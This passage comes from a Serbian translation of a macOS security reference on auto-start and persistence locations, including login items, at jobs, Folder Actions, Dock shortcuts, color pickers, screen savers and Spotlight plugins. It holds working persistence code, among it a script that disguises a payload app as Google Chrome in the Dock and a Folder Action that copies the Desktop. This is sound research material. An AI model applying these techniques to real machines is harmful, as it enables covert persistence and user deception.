Za plist za pokretanje koji je uključen u paket, razrešite `BundleProgram` **u odnosu na koren paketa aplikacije** (na primer `Contents/MacOS/Helper`), kako nalažu [Apple-ova uputstva za migraciju upravljanja uslugama](https://developer.apple.com/documentation/servicemanagement/updating-helper-executables-from-earlier-versions-of-macos). Inventar direktorijuma `/Applications` na istraživačkom Mac računaru, obavljen samo uz čitanje, pronašao je 14 unosa pomoćnih aplikacija u paketima i pet deklaracija `BundleProgram`; sve ciljne putanje su razrešene, a dve su prošle proveru mogućnosti upisa od strane korisnika. Ta provera **ne** potvrđuje da je bilo koja od pomoćnih aplikacija registrovana, omogućena, izvršna nakon provere potpisa ili dostupna sandboxu. `sfltool dumpbtm` je naveo 150 imenovanih zapisa na ovom Mac računaru; to je pomoćno sredstvo za pregled, a ne provera da li se svaki zapis izvršava.

Starijim stavkama za prijavu može da se upravlja i putem Apple događaja. Moguće ih je izlistati, dodati i ukloniti iz komandne linije, ali njihovo dodavanje menja trajnu konfiguraciju prijave korisnika i može da zahteva odobrenje za automatizaciju:<sup>[[15]](#references)</sup>

```bash
#List all items:
osascript -e 'tell application "System Events" to get the name of every login item'

#Add an item:
osascript -e 'tell application "System Events" to make login item at end with properties {path:"/path/to/itemname", hidden:false}'

#Remove an item:
osascript -e 'tell application "System Events" to delete login item "itemname"'
```

`~/Library/Application Support/com.apple.backgroundtaskmanagementagent` је детаљ имплементације, а не подржана локација за инсталирање корисног садржаја простим уписивањем датотеке. Старији API `SMLoginItemSetEnabled` замењен је API-јем `SMAppService` за нове помоћне апликације; путања `/var/db/com.apple.xpc.launchd/loginitems.501.plist` која се раније наводила на страници није постојала на тестном рачунару са macOS 26.5.2. При процени савремених ставки за пријаву користите API за регистрацију и стање у системском korisničkom interfejsu, a ne pretpostavljenu putanju do baze podataka.

### <span class="translation-source-anchor" id="zip-as-login-item"></span>ZIP kao stavka za prijavu

(Pogledajte prethodni odeljak o stavkama za prijavu; ovo je njegovo proširenje)

Ako sačuvate **ZIP** datoteku kao **Stavku za prijavu** , **`Archive Utility`** će je otvoriti. Ako je, na primer, ZIP sačuvan u **`~/Library`** i sadržao fasciklu **`LaunchAgents/file.plist`** sa backdoorom, ta fascikla će biti napravljena (ne postoji podrazumevano), a plist će biti dodat, tako da će se sledeći put kada se korisnik prijavi **izvršiti backdoor naveden u plist-u**.

Druga mogućnost je da napravite datoteke **`.bash_profile`** i **`.zshenv`** u korisnikovoj HOME fascikli, tako da bi ova tehnika i dalje funkcionisala ako fascikla LaunchAgents već postoji.

### <span class="translation-source-anchor" id="at"></span>U

Opis: [https://theevilbit.github.io/beyond/beyond_0014/](https://theevilbit.github.io/beyond/beyond_0014/)<sup>[[16]](#references)</sup>

- Korisno za zaobilaženje sandboxa: [✅](https://emojipedia.org/check-mark-button)
  - Ali morate da **izvršite** **`at`** , a ono mora biti **omogućeno**
- Zaobilaženje TCC-a: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-13"></span>Lokacija

- Potrebno je da **izvršite** **`at`** , a ono mora biti **omogućeno**

#### <span class="translation-source-anchor" id="description-4"></span>**Opis**

Zadaci `at` služe za **zakazivanje jednokratnih zadataka** koji će se izvršiti u određeno vreme. Za razliku od cron zadataka, zadaci `at` automatski se uklanjaju nakon izvršavanja. Važno je napomenuti da ovi zadaci ostaju sačuvani i nakon ponovnog pokretanja sistema, što ih u određenim okolnostima čini potencijalnim bezbednosnim rizikom.<sup>[[16]](#references)</sup>

U priloženoj datoteci `com.apple.atrun.plist` stoji `Disabled = true`, ali launchd odvojeno čuva efektivna podešavanja za omogućavanje i onemogućavanje. Na testnoj mašini sa macOS-om 26.5.2, komanda `launchctl print-disabled system` prikazala je `com.apple.atrun` kao **omogućeno** , uprkos tom ključu u priloženoj datoteci. Proverite efektivno stanje pre nego što tvrdite da će se zadaci `at` izvršavati:

```bash
launchctl print-disabled system | grep 'com.apple.atrun'
launchctl print system/com.apple.atrun
```

Administrator može da omogući onemogućenu uslugu `atrun` pomoću komande `launchctl`; sledeći istorijski primer menja stanje sistemske usluge i **nije** pokrenut na istraživačkom Mac računaru:

```bash
sudo launchctl load -F /System/Library/LaunchDaemons/com.apple.atrun.plist
```

Ovo će napraviti datoteku za jedan sat:

```bash
echo "echo 11 > /tmp/at.txt" | at now+1
```

Proverite red zadataka pomoću komande `atq:`

```shell-session
sh-3.2# atq
26	Tue Apr 27 00:46:00 2021
22	Wed Apr 28 00:29:00 2021
```

Iznad možemo da vidimo dva zakazana zadatka. Detalje zadatka možemo da prikažemo pomoću komande `at -c JOBNUMBER`

```shell-session
sh-3.2# at -c 26
#!/bin/sh
# atrun uid=0 gid=0
# mail csaby 0
umask 22
SHELL=/bin/sh; export SHELL
TERM=xterm-256color; export TERM
USER=root; export USER
SUDO_USER=csaby; export SUDO_USER
SUDO_UID=501; export SUDO_UID
SSH_AUTH_SOCK=/private/tmp/com.apple.launchd.co51iLHIjf/Listeners; export SSH_AUTH_SOCK
__CF_USER_TEXT_ENCODING=0x0:0:0; export __CF_USER_TEXT_ENCODING
MAIL=/var/mail/root; export MAIL
PATH=/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin; export PATH
PWD=/Users/csaby; export PWD
SHLVL=1; export SHLVL
SUDO_COMMAND=/usr/bin/su; export SUDO_COMMAND
HOME=/var/root; export HOME
LOGNAME=root; export LOGNAME
LC_CTYPE=UTF-8; export LC_CTYPE
SUDO_GID=20; export SUDO_GID
_=/usr/bin/at; export _
cd /Users/csaby || {
	 echo 'Execution directory inaccessible' >&2
	 exit 1
}
unset OLDPWD
echo 11 > /tmp/at.txt
```

> [!WARNING]
> Ako AT zadaci nisu omogućeni, napravljeni zadaci neće biti izvršeni.

**Datoteke zadataka** nalaze se u fascikli `/private/var/at/jobs/`

```
sh-3.2# ls -l /private/var/at/jobs/
total 32
-rw-r--r--  1 root  wheel    6 Apr 27 00:46 .SEQ
-rw-------  1 root  wheel    0 Apr 26 23:17 .lockfile
-r--------  1 root  wheel  803 Apr 27 00:46 a00019019bdcd2
-rwx------  1 root  wheel  803 Apr 27 00:46 a0001a019bdcd2
```

Naziv datoteke sadrži red, broj zadatka i vreme njegovog pokretanja. Na primer, pogledajmo `a0001a019bdcd2`.

- `a` - ovo je red čekanja
- `0001a` - broj posla u heksadecimalnom zapisu, `0x1a = 26`
- `019bdcd2` - vreme u heksadecimalnom zapisu. Predstavlja broj minuta proteklih od epohe. `0x019bdcd2` je `26991826` u decimalnom zapisu. Ako ga pomnožimo sa 60, dobijamo `1619509560`, što odgovara vremenu `GMT: 2021. April 27., Tuesday 7:46:00`.

Ako ispišemo datoteku posla, videćemo da sadrži iste informacije koje smo dobili pomoću `at -c`.

### <span class="translation-source-anchor" id="calendar-open-file-alerts"></span>Upozorenja Kalendara za otvaranje datoteke

- **Cilj upisa:** Izvršni paket aplikacije ili druga datoteka koju je događaj u Kalendaru **već izabrao** u svom prilagođenom upozorenju **Otvori datoteku** . Kreiranje ili uređivanje samog upozorenja zahteva pristup tom događaju u Kalendaru putem aplikacije Kalendar ili odobrenog izvora podataka kalendara; nasumično upisivanje datoteke ne kreira upozorenje.
- **Okidač:** Zakazano vreme upozorenja na Mac računaru na kom Kalendar obrađuje događaj. Ponavljajući događaj može ponavljati radnju. [Aktuelno uputstvo kompanije Apple za Kalendar](https://support.apple.com/guide/calendar/icl1012/mac) potvrđuje opciju upozorenja **Prilagođeno → Otvori datoteku** u macOS-u 26.
- **Identitet izvršavanja i ograničenja:** Kalendar otvara izabranu datoteku za prijavljenog korisnika pomoću aplikacije koja je povezana s njom. Pokretanjem paketa aplikacije može se izvršiti njegov kôd kao taj korisnik, uz poštovanje Gatekeeper-a, karantina i drugih provera macOS-a. Obična skriptna datoteka može se samo otvoriti u uređivaču; samo njena ekstenzija ne dokazuje da će se kôd izvršiti.

Da biste bezbedno procenili potencijalnu datoteku, pregledajte upozorenje događaja u Kalendaru i dozvole izabrane datoteke. Ovaj put je dokumentovan na osnovu uputstva kompanije Apple i **nije** isproban na istraživačkom Mac računaru, jer bi testiranje izmenilo kalendar koji se aktivno koristi i zahtevalo čekanje na događaj na radnoj površini. U privremenom korisničkom nalogu može se izabrati paket aplikacije koji sadrži samo oznaku, podesiti upozorenje Otvori datoteku za neki bliski budući trenutak, potvrditi pokretanje, a zatim izbrisati događaj i aplikaciju.

### <span class="translation-source-anchor" id="shortcuts-automations-on-macos"></span>Automatizacije aplikacije Shortcuts u macOS-u

- **Cilj upisa:** Izvršna datoteka na koju se radnja prečice **već poziva** ili postojeća prečica koju ovlašćeni korisnik može da izmeni. Nasumična datoteka `.shortcut` ili upis u nedokumentovanu bazu podataka aplikacije Shortcuts nije podržan način registrovanja automatizacije.
- **Okidač i identitet:** Prethodno konfigurisani, omogućeni događaj automatizacije, kao što je doba dana ili događaj aplikacije, pokreće prečicu za prijavljenog korisnika. [Aktuelno uputstvo kompanije Apple za automatizacije na Mac računaru](https://support.apple.com/guide/shortcuts-mac/add-automations-apdfbdbd7123/mac) navodi podržane događaje, objašnjava kada automatizacija može da se pokrene bez pitanja i opisuje uklanjanje okidača. [Apple-ovo uputstvo o privatnosti aplikacije Shortcuts](https://support.apple.com/guide/shortcuts-mac/apdfeb05586f/mac) zahteva opciju **Dozvoli pokretanje skripti** za radnje skripti, a pojedinačne radnje i dalje mogu zahtevati dozvole.

Ovo je uslovni put od upisa do izvršavanja **samo kada postojeća radnja učitava ciljnu datoteku u koju može da se upisuje**. Kreiranje nove automatizacije putem korisničkog interfejsa menja aktivna podešavanja i nije pokušano na istraživačkom Mac računaru. U privremenom korisničkom nalogu vlasnik može da konfiguriše prečicu zasnovanu na dobu dana čija skripta dodiruje datoteku `/tmp/ht-shortcuts-marker`, omogući potrebne dozvole, potvrdi postojanje oznake nakon događaja, a zatim izbriše automatizaciju, prečicu i oznaku.

### <span class="translation-source-anchor" id="automator-actions-and-quick-actions"></span>Radnje Automator-a i brze radnje

- **Ciljevi upisa:** `~/Library/Automator/*.action` (korisnik) i `/Library/Automator/*.action` (administrator) za pakete radnji. Sačuvan tok rada brze radnje obično se čuva u `~/Library/Services/*.workflow`; proverite stvarnu putanju toka rada koju je izabrao korisnik. [Referenca za okvir Automator kompanije Apple](https://developer.apple.com/documentation/automator) navodi direktorijume u kojima se traže radnje.
- **Okidač:** Automator učitava dostupne pakete radnji kada se pokrene, ali se zadatak radnje izvršava kada se pokrene tok rada koji je koristi. Brza radnja se pokreće kada je korisnik izabere u Finderu, meniju Services ili drugom dostupnom meniju. Tok rada Folder Action pokreće se kada se stavke dodaju u njegovu **već povezanu** fasciklu, a tok rada Calendar Alarm pokreće se u vreme njegovog događaja. [Apple-ovi tipovi tokova rada](https://support.apple.com/guide/automator/aut7cac58839/mac) razlikuju ove događaje. Samo pisanje radnje ili toka rada ne povezuje fasciklu niti zakazuje događaj u kalendaru.
- **Identitet izvršavanja i uslovi:** Nalog koji pokreće tok rada; Automator ili aplikacija koja ga poziva moraju da učitaju radnju, a sva trenutno važeća pravila za potpisivanje koda ili provere privatnosti moraju to da dozvole. Paket radnje sa dozvolom za upis na koji se već poziva aktivan tok rada razlikuje se od instaliranja nove radnje i čekanja da bude izabrana.

Korisnički direktorijumi `Automator` i `Services` bili su prisutni na testnom Mac računaru sa macOS 26.5.2; `/Library/Automator` nije postojao. Nijedan aktivan tok rada nije napravljen, povezan niti pokrenut. Koristite privremeni nalog i radnju/tok rada koji samo postavlja oznaku da biste potvrdili određenu putanju učitavanja. Poseban odeljak [Folder Actions](#folder-actions) detaljnije obrađuje taj izvor događaja.

### <span class="translation-source-anchor" id="folder-actions"></span>Radnje fascikli

Opis: [https://theevilbit.github.io/beyond/beyond_0024/](https://theevilbit.github.io/beyond/beyond_0024/)<sup>[[17]](#references)</sup>\
Opis: [https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)<sup>[[18]](#references)</sup>

- Korisno za zaobilaženje izolovanog okruženja: [✅](https://emojipedia.org/check-mark-button)
  - Ali morate biti u mogućnosti da pozovete `osascript` sa argumentima da biste kontaktirali **`System Events`** i podesili Folder Actions
- Zaobilaženje TCC-a: [🟠](https://emojipedia.org/large-orange-circle)
  - Ima neke osnovne TCC dozvole, kao što su pristup radnoj površini, dokumentima i preuzimanjima

#### <span class="translation-source-anchor" id="location-14"></span>Lokacija

- **`/Library/Scripts/Folder Action Scripts`**
  - Potrebna su administratorska prava
  - **Okidač**: Pristup navedenoj fascikli
- **`~/Library/Scripts/Folder Action Scripts`**
  - **Okidač**: Pristup navedenoj fascikli

#### <span class="translation-source-anchor" id="description--exploitation-10"></span>Opis i iskorišćavanje

Folder Actions su skripte koje se automatski pokreću pri promenama u fascikli, na primer pri dodavanju ili uklanjanju stavki, kao i pri drugim radnjama, poput otvaranja prozora fascikle ili promene njegove veličine. Ove radnje mogu se koristiti za različite zadatke i pokretati na različite načine, na primer preko korisničkog interfejsa Findera ili terminalskih komandi.<sup>[[17]](#references)[[18]](#references)</sup>

Da biste podesili Folder Actions, možete, na primer:

1. Креирање тока рада за радње фасцикле помоћу апликације [Automator](https://support.apple.com/guide/automator/welcome/mac) и његово инсталирање као услуге.
2. Ручно додавање скрипте преко ставке Folder Actions Setup у контекстном менију фасцикле.
3. Коришћење OSAScript-а за слање порука Apple Event апликацији `System Events.app` ради програмског подешавања радње фасцикле.
   - Овај метод је нарочито користан за уграђивање радње у систем, чиме се постиже одређени ниво постојаности.

Следећа скрипта је пример онога што може да изврши радња фасцикле:

```applescript
// source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

Да би наведена скрипта могла да се користи у радњама фасцикле, компајлирајте је помоћу:

```bash
osacompile -l JavaScript -o folder.scpt source.js
```

Када се скрипта компајлира, подесите радње фасцикле тако што ћете извршити скрипту испод. Ова скрипта ће глобално омогућити радње фасцикле и посебно повезати претходно компајлирану скрипту са фасциклом Desktop.

```javascript
// Enabling and attaching Folder Action
var se = Application("System Events")
se.folderActionsEnabled = true
var myScript = se.Script({ name: "source.js", posixPath: "/tmp/source.js" })
var fa = se.FolderAction({ name: "Desktop", path: "/Users/username/Desktop" })
se.folderActions.push(fa)
fa.scripts.push(myScript)
```

Покрените скрипту за подешавање командом:

```bash
osascript -l JavaScript /Users/username/attach.scpt
```

- Ево како да ову постојаност подесите преко графичког интерфејса:

Ово је скрипта која ће се извршити:

```applescript:source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

Компајлирајте је командом: `osacompile -l JavaScript -o folder.scpt source.js`

Преместите је у:

```bash
mkdir -p "$HOME/Library/Scripts/Folder Action Scripts"
mv /tmp/folder.scpt "$HOME/Library/Scripts/Folder Action Scripts"
```

Затим отворите апликацију `Folder Actions Setup`, изаберите **фасциклу коју желите да надгледате** и у вашем случају изаберите **`folder.scpt`** (у мом случају сам је назвао output2.scp):

<figure><img src="../images/image (39).png" alt="" width="297"><figcaption></figcaption></figure>

Сада, ако отворите ту фасциклу помоћу апликације **Finder**, скрипта ће се извршити.

Ова конфигурација је сачувана у **plist** датотеци која се налази у **`~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`** , у формату base64.

Сада покушајмо да подесимо ову постојаност без приступа графичком интерфејсу:

1. **Копирајте `~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`** у `/tmp` као резервну копију:
   - `cp ~/Library/Preferences/com.apple.FolderActionsDispatcher.plist /tmp`
2. **Уклоните** управо подешене радње фасцикле:

<figure><img src="../images/image (40).png" alt=""><figcaption></figcaption></figure>

Сада када имамо празно окружење

3. Копирајте резервну датотеку: `cp /tmp/com.apple.FolderActionsDispatcher.plist ~/Library/Preferences/`
4. Отворите Folder Actions Setup.app да бисте учитали ову конфигурацију: `open "/System/Library/CoreServices/Applications/Folder Actions Setup.app/"`

> [!CAUTION]
> Ово мени није успело, али ово су упутства из чланка:(

### <span class="translation-source-anchor" id="dock-shortcuts"></span>Пречице у Dock-у

Чланак: [https://theevilbit.github.io/beyond/beyond_0027/](https://theevilbit.github.io/beyond/beyond_0027/)<sup>[[19]](#references)</sup>

- Korisno za zaobilaženje sandboxa: [✅](https://emojipedia.org/check-mark-button)
  - Ali morate imati instaliranu zlonamernu aplikaciju unutar sistema
- Zaobilaženje TCC-a: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-15"></span>Lokacija

- `~/Library/Preferences/com.apple.dock.plist`
  - **Okidač**: Kada korisnik klikne na aplikaciju u Dock-u

#### <span class="translation-source-anchor" id="description--exploitation-11"></span>Opis i iskorišćavanje

Sve aplikacije koje se pojavljuju u Dock-u navedene su u plist datoteci: **`~/Library/Preferences/com.apple.dock.plist`**<sup>[[19]](#references)</sup>

Moguće je **dodati aplikaciju** samo pomoću:

```bash
# Add /System/Applications/Books.app
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/System/Applications/Books.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'

# Restart Dock
killall Dock
```

Uz malo **socijalnog inženjeringa** , možete se **predstaviti kao, na primer, Google Chrome** u Dock-u, a zapravo izvršiti sopstvenu skriptu:

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
echo '#!/bin/sh
open /Applications/Google\ Chrome.app/ &
touch /tmp/ImGoogleChrome' > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << EOF > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
killall Dock
```

### <span class="translation-source-anchor" id="input-methods"></span>Metode unosa

- **Cilj za upisivanje:** Paket aplikacije metode unosa koji sadrži kod, instaliran u `~/Library/Input Methods/` (korisnički) ili `/Library/Input Methods/` (administratorski). Ovo se razlikuje od Appleovih običnih tekstualnih datoteka za mapiranje tastature `.inputplugin`, koje same po sebi ne predstavljaju proizvoljni kodni sadržaj.
- **Okidač:** Korisnik dodaje/omogućava izvor unosa u odeljku **System Settings → Keyboard → Text Input** , a zatim ga bira ili koristi. Samo kopiranje paketa u direktorijum ne dokazuje da će ga macOS pokrenuti. [Appleov aktuelni vodič za izvore unosa](https://support.apple.com/guide/mac-help/mchl84525d76/mac) opisuje omogućavanje i prebacivanje između izvora; [Appleova dokumentacija za InputMethodKit](https://developer.apple.com/documentation/inputmethodkit) obrađuje metode unosa koje sadrže kod.
- **Identitet izvršavanja i uslovi:** Metoda se pokreće u kontekstu prijavljenog korisnika, uz proveru registracije metode unosa, potpisivanja koda i aktuelnih bezbednosnih provera macOS-a. Za postojeće omogućene metode čija je izvršna datoteka upisiva potrebni su zasebna provera putanje i pregled potpisa.

Appleova [starija napomena o metodama unosa trećih strana](https://developer.apple.com/library/archive/qa/qa1810/_index.html) već je upozoravala da kopiranje određenih metoda palete u ove direktorijume ne znači čak ni da će se pojaviti u izvorima unosa. Na istraživačkom Mac računaru sa macOS-om 26.5.2 korisnički direktorijum postoji, ali nijedan paket nije instaliran niti aktiviran, pa je ovo dokumentovana uslovna putanja, a ne rezultat lokalnog izvršavanja.

### <span class="translation-source-anchor" id="color-pickers"></span>Birači boja

Opis: [https://theevilbit.github.io/beyond/beyond_0017](https://theevilbit.github.io/beyond/beyond_0017/)<sup>[[20]](#references)</sup>

- Korisno za zaobilaženje sandboxa: [🟠](https://emojipedia.org/large-orange-circle)
  - Potrebno je da se dogodi veoma specifična radnja
  - Završićete u drugom sandboxu
- Zaobilaženje TCC-a: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-16"></span>Lokacija

- `/Library/ColorPickers`
  - Potreban je root pristup
  - Okidač: korišćenje birača boja
- `~/Library/ColorPickers`
  - Okidač: korišćenje birača boja

#### <span class="translation-source-anchor" id="description--exploit"></span>Opis i eksploatacija

**Kompajlirajte** paket birača boja sa svojim kodom (možete koristiti [**ovaj, na primer**](https://github.com/viktorstrate/color-picker-plus)) i dodajte konstruktor (kao u odeljku [Čuvar ekrana](macos-auto-start-locations.md#screen-saver)) i kopirajte paket u `~/Library/ColorPickers`.<sup>[[20]](#references)</sup>

Zatim, kada se aktivira birač boja, trebalo bi da se izvrši i vaš paket.

To je moguće samo ako kompatibilna aplikacija otvori sistemski panel za izbor boja i izabere instalirani birač. [Appleov vodič za panel za izbor boja](https://developer.apple.com/library/archive/documentation/Cocoa/Conceptual/DrawColor/Tasks/AddingColorPickers.html) opisuje zastarele lokacije paketa. Provera lokalne putanje otkrila je zastarelu XPC uslugu za birač boja, ali na istraživačkom Mac računaru nijedan birač nije bio instaliran niti učitan; samo na osnovu putanje nemojte zaključivati da je zaobiđen TCC.

Imajte na umu da binarni fajl koji učitava vašu biblioteku ima **veoma restriktivno izolovano okruženje**: `/System/Library/Frameworks/AppKit.framework/Versions/C/XPCServices/LegacyExternalColorPickerService-x86_64.xpc/Contents/MacOS/LegacyExternalColorPickerService-x86_64`

```bash
[Key] com.apple.security.temporary-exception.sbpl
	[Value]
		[Array]
			[String] (deny file-write* (home-subpath "/Library/Colors"))
			[String] (allow file-read* process-exec file-map-executable (home-subpath "/Library/ColorPickers"))
			[String] (allow file-read* (extension "com.apple.app-sandbox.read"))
```

### <span class="translation-source-anchor" id="finder-sync-plugins"></span>Dodaci za sinhronizaciju sa Finderom

**Opis**: [https://theevilbit.github.io/beyond/beyond_0026/](https://theevilbit.github.io/beyond/beyond_0026/)<sup>[[21]](#references)</sup>\
**Opis**: [https://objective-see.org/blog/blog_0x11.html](https://objective-see.org/blog/blog_0x11.html)<sup>[[22]](#references)</sup>

- Korisno za zaobilaženje izolovanog okruženja: **Ne, jer morate da pokrenete sopstvenu aplikaciju**
- Zaobilaženje TCC-a: Zavisi od izolovanog okruženja i dozvola omogućenog dodatka; nije utvrđeno opšte zaobilaženje.

#### <span class="translation-source-anchor" id="location-17"></span>Lokacija

- Određena aplikacija

#### <span class="translation-source-anchor" id="description--exploit-1"></span>Opis i eksploatacija

Primer aplikacije sa Finder Sync dodatkom [**možete pronaći ovde**](https://github.com/D00MFist/InSync).

Aplikacije mogu da imaju `Finder Sync Extensions`. Ovaj dodatak se nalazi u aplikaciji koja će biti pokrenuta. Pored toga, da bi dodatak mogao da izvršava svoj kod, **mora biti potpisan** važećim Apple sertifikatom za programere, mora da radi u **izolovanom okruženju** (mada se mogu dodati blaži izuzeci) i mora biti registrovan nečim poput:<sup>[[21]](#references)[[22]](#references)</sup>

Instalirani dodatak takođe mora biti **omogućen** i pozvan za odgovarajuću lokaciju ili stavku u Finderu; nije dovoljno napisati proizvoljan `.appex` paket. [Appleov API za Finder Sync](https://developer.apple.com/documentation/findersync/fifindersynccontroller/isextensionenabled) prikazuje da li je dodatak omogućen. Команде `pluginkit` у наставку илуструју експлицитну регистрацију и омогућавање, а не аутоматско покретање само на основу датотеке. Овај поступак је проверен у документацији; на истраживачки Mac није инсталирано нити омогућено ниједно ново проширење.

```bash
pluginkit -a /Applications/FindIt.app/Contents/PlugIns/FindItSync.appex
pluginkit -e use -i com.example.InSync.InSync
```

### <span class="translation-source-anchor" id="screen-saver"></span>Чувар екрана

Опис поступка: [https://theevilbit.github.io/beyond/beyond_0016/](https://theevilbit.github.io/beyond/beyond_0016/)<sup>[[23]](#references)</sup>\
Опис поступка: [https://posts.specterops.io/saving-your-access-d562bf5bf90b](https://posts.specterops.io/saving-your-access-d562bf5bf90b)<sup>[[24]](#references)</sup>

- Корисно за заобилажење sandbox-а: [🟠](https://emojipedia.org/large-orange-circle)
  - Али завршићете у уобичајеном sandbox-у апликације
- Заобилажење TCC-а: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-18"></span>Локација

- `/System/Library/Screen Savers`
  - Потребан је root приступ
  - **Окидач**: Изаберите чувар екрана
- `/Library/Screen Savers`
  - Потребан је root приступ
  - **Окидач**: Изаберите чувар екрана
- `~/Library/Screen Savers`
  - **Окидач**: Изаберите чувар екрана

<figure><img src="../images/image (38).png" alt="" width="375"><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="description--exploit-2"></span>Опис и експлоатација

Направите нови пројекат у Xcode-у и изаберите шаблон за генерисање новог **чувара екрана**. Затим му додајте свој код, на пример, следећи код за генерисање евиденције.<sup>[[23]](#references)[[24]](#references)</sup>

**Изградите** га и копирајте пакет `.saver` у **`~/Library/Screen Savers`**. Затим отворите графички интерфејс за чувар екрана и само кликните на њега; требало би да генерише много записа у евиденцији:

```bash
sudo log stream --style syslog --predicate 'eventMessage CONTAINS[c] "hello_screensaver"'

Timestamp                       (process)[PID]
2023-09-27 22:55:39.622369+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver void custom(int, const char **)
2023-09-27 22:55:39.622623+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver -[ScreenSaverExampleView initWithFrame:isPreview:]
2023-09-27 22:55:39.622704+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver -[ScreenSaverExampleView hasConfigureSheet]
```

> [!CAUTION]
> Имајте на уму да унутар права приступа бинарне датотеке која учитава овај код (`/System/Library/Frameworks/ScreenSaver.framework/PlugIns/legacyScreenSaver.appex/Contents/MacOS/legacyScreenSaver`) налази се **`com.apple.security.app-sandbox`** , па ћете бити **унутар уобичајеног sandbox-а апликације**.

Код чувара екрана:

```objectivec
//
//  ScreenSaverExampleView.m
//  ScreenSaverExample
//
//  Created by Carlos Polop on 27/9/23.
//

#import "ScreenSaverExampleView.h"

@implementation ScreenSaverExampleView

- (instancetype)initWithFrame:(NSRect)frame isPreview:(BOOL)isPreview
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    self = [super initWithFrame:frame isPreview:isPreview];
    if (self) {
        [self setAnimationTimeInterval:1/30.0];
    }
    return self;
}

- (void)startAnimation
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super startAnimation];
}

- (void)stopAnimation
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super stopAnimation];
}

- (void)drawRect:(NSRect)rect
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super drawRect:rect];
}

- (void)animateOneFrame
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return;
}

- (BOOL)hasConfigureSheet
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return NO;
}

- (NSWindow*)configureSheet
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return nil;
}

__attribute__((constructor))
void custom(int argc, const char **argv) {
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
}

@end
```

### <span class="translation-source-anchor" id="spotlight-plugins"></span>Додаци Spotlight-а

опис поступка: [https://theevilbit.github.io/beyond/beyond_0011/](https://theevilbit.github.io/beyond/beyond_0011/)<sup>[[25]](#references)</sup>

- Корисно за заобилажење sandbox-а: [🟠](https://emojipedia.org/large-orange-circle)
  - Али завршићете у sandbox-у апликације
- Заобилажење TCC-а: [🔴](https://emojipedia.org/large-red-circle)
  - Сандбокс делује веома ограничено

#### <span class="translation-source-anchor" id="location-19"></span>Локација

- `~/Library/Spotlight/`
  - **Окидач**: Креирана је нова датотека са екстензијом којом управља додатак Spotlight.
- `/Library/Spotlight/`
  - **Окидач**: Креирана је нова датотека са екстензијом којом управља додатак Spotlight.
  - Потребан је root приступ
- `/System/Library/Spotlight/`
  - **Окидач**: Креирана је нова датотека са екстензијом којом управља додатак Spotlight.
  - Потребан је root приступ
- `Some.app/Contents/Library/Spotlight/`
  - **Окидач**: Креирана је нова датотека са екстензијом којом управља додатак Spotlight.
  - Потребна је нова апликација

#### <span class="translation-source-anchor" id="description--exploitation-12"></span>Опис и експлоатација

Spotlight је уграђена функција претраге у macOS-у, осмишљена да корисницима пружи **брз и свеобухватан приступ подацима на њиховим рачунарима**.\
